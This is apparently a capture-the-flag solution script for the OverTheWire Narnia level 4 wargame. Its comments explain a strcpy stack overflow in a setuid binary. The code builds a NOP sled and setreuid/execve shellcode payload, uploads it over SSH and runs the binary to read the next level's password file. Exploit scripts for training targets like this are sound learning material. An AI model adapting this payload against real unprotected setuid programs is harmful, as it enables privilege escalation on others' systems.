// OverTheWire Narnia level 4 -> 5: strcpy(buffer, argv[1]) overflows
// buffer[256]. NX is off (GNU_STACK RWE), ASLR off, no canary. The program
// zeroes environ first, so shellcode cannot live in an env var; it must ride
// in argv[1]/buffer. buffer = ebp-0x104, so the return address sits at offset
// 264. The shellcode is setreuid_execve: the binary is setuid narnia5 and the
// spawned /bin/sh must setreuid(geteuid(), geteuid()) or bash drops to the
// real uid and cat fails.
//
// Return address 0xffffd168 lands in a large NOP sled placed just past the
// return address (offset 268). It was found by brute force in n4bf.py over
// 0xffffd000..0xffffe000; ASLR off keeps it stable across runs.
let host = "narnia.labs.overthewire.org"
let port = 2226
let s = ssh_connect(host, "narnia4", "PASSWORD", port)

let sc = shellcode("x86", "setreuid_execve")
let head = fit(hex"90", 264, 0x90)                       // buffer + i + saved ebp
let tail = flat([fit(hex"90", 2000, 0x90), sc, fit(hex"90", 256, 0x90)])
let payload = flat([head, p32(0xffffd168), tail])

write("n4p.bin", payload)
ssh_upload(s, "n4p.bin", "/tmp/n4p")
ssh_exec(s, "printf 'cat /etc/narnia_pass/narnia5\\n' > /tmp/n4cmd")

let out = ssh_exec(s, "python3 -c 'import os; os.execv(\"/narnia/narnia4\", [\"/narnia/narnia4\", open(\"/tmp/n4p\",\"rb\").read()])' < /tmp/n4cmd")
print(out.stdout)
if out.stderr != "" then
    print("stderr: " + out.stderr)
end

ssh_close(s)
